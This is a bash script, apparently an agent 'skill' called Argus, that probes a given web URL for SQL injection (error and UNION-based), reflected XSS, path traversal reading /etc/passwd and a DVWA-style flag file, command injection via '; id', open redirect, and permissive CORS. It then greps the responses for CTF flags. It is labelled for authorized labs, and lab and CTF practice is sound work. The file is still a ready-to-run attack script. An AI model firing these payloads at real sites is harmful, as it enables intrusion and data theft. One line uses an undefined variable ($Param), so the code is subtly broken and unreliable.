#!/usr/bin/env bash
# =============================================================================
# Argus Shell Skill: web_probes.sh
# OWASP-style web probes: SQLi, XSS, LFI, command injection, open redirect, CORS.
# Uses curl only. Flags ICSS/THM/CTF/OWASP-shaped strings and proof indicators.
# Authorized labs only.
# =============================================================================
set -uo pipefail

BASE_URL="${1:-}"
PARAM="${2:-id}"
if [[ -z "$BASE_URL" ]]; then
    echo "usage: $0 <base_url> [param]" >&2
    exit 2
fi

say() { printf '%s\n' "$*"; }

FLAG_RE='ICSS\{[^}]+\}|THM\{[^}]+\}|FLAG\{[^}]+\}|flag\{[^}]+\}|CTF\{[^}]+\}|OWASP\{[^}]+\}'
GET() { curl -sS -L --max-time 15 "$1" 2>/dev/null; }

echo "[web_probes] base=$BASE_URL param=$PARAM"

# ---------- SQLi error probing ----------
for payload in "'" "\"'" "1%27" "1'%20OR%20'1'='1"; do
    out="$(GET "$BASE_URL?$PARAM=$payload")"
    if echo "$out" | grep -iE 'sql syntax|mysql|ora-[0-9]{5}|postgresql|sqlite|syntax error|unclosed quotation' >/dev/null 2>&1; then
        echo "web.sqli	error	$BASE_URL?$PARAM=$payload	SQL error signature"
    fi
    if echo "$out" | grep -E "$FLAG_RE" >/dev/null 2>&1; then
        echo "web.sqli	flag	$BASE_URL?$Param=$payload	$(echo "$out" | grep -Eo "$FLAG_RE" | head -1)"
    fi
done

# ---------- UNION-based SQLi ----------
union_out="$(GET "$BASE_URL?$PARAM=1%27%20union%20select%20null,@@version--+")"
if echo "$union_out" | grep -iE '[0-9]+\.[0-9]+\.[0-9]+' >/dev/null 2>&1; then
    echo "web.sqli.union	confirmed	$BASE_URL?$PARAM=1'union select null,@@version--+	version leak"
fi

# ---------- XSS reflection ----------
xss_marker="ARGUSXSS_${RANDOM}"
xss_out="$(GET "$BASE_URL?$PARAM=$xss_marker")"
if echo "$xss_out" | grep -F "$xss_marker" >/dev/null 2>&1; then
    echo "web.xss	reflected	$BASE_URL?$PARAM=$xss_marker	canary reflected"
fi

# ---------- LFI ----------
lfi_out="$(GET "$BASE_URL?$PARAM=../../../../../../etc/passwd")"
if echo "$lfi_out" | grep -E 'root:[x*]:[0-9]+:[0-9]+:' >/dev/null 2>&1; then
    echo "web.lfi	confirmed	$BASE_URL?$PARAM=../../../../../../etc/passwd	/etc/passwd leak"
fi

lfi_flag="$(GET "$BASE_URL?$PARAM=../../../../../../var/www/html/hackable/flags/fi.php")"
if echo "$lfi_flag" | grep -E 'Bond|Sherlock|Romeo|pool' >/dev/null 2>&1; then
    echo "web.lfi	flag	$BASE_URL?$PARAM=../../../../../../var/www/html/hackable/flags/fi.php	flag file read"
fi

# ---------- Command injection ----------
cmd_out="$(GET "$BASE_URL?$PARAM=127.0.0.1%20-c%201%20%3B%20id")"
if echo "$cmd_out" | grep -E 'uid=[0-9]+' >/dev/null 2>&1; then
    echo "web.rce	confirmed	$BASE_URL?$PARAM=127.0.0.1 -c 1; id	command execution"
fi

# ---------- Open redirect ----------
redir_out="$(curl -sS -I --max-time 10 "$BASE_URL?$PARAM=http://argus-canary.example" 2>/dev/null)"
if echo "$redir_out" | grep -iE 'location:.*argus-canary' >/dev/null 2>&1; then
    echo "web.open_redirect	confirmed	$BASE_URL?$PARAM=http://argus-canary.example	off-site redirect"
fi

# ---------- CORS ----------
cors_out="$(curl -sS -I -H 'Origin: https://argus-cors.example' "$BASE_URL" 2>/dev/null)"
acao="$(echo "$cors_out" | grep -i 'access-control-allow-origin' | head -1)"
acac="$(echo "$cors_out" | grep -i 'access-control-allow-credentials' | head -1)"
if echo "$acao" | grep -qiE 'argus-cors|\*' && echo "$acac" | grep -qi 'true'; then
    echo "web.cors	permissive	$BASE_URL	ACAO=$acao ACAC=$acac"
fi

echo "[web_probes] done"
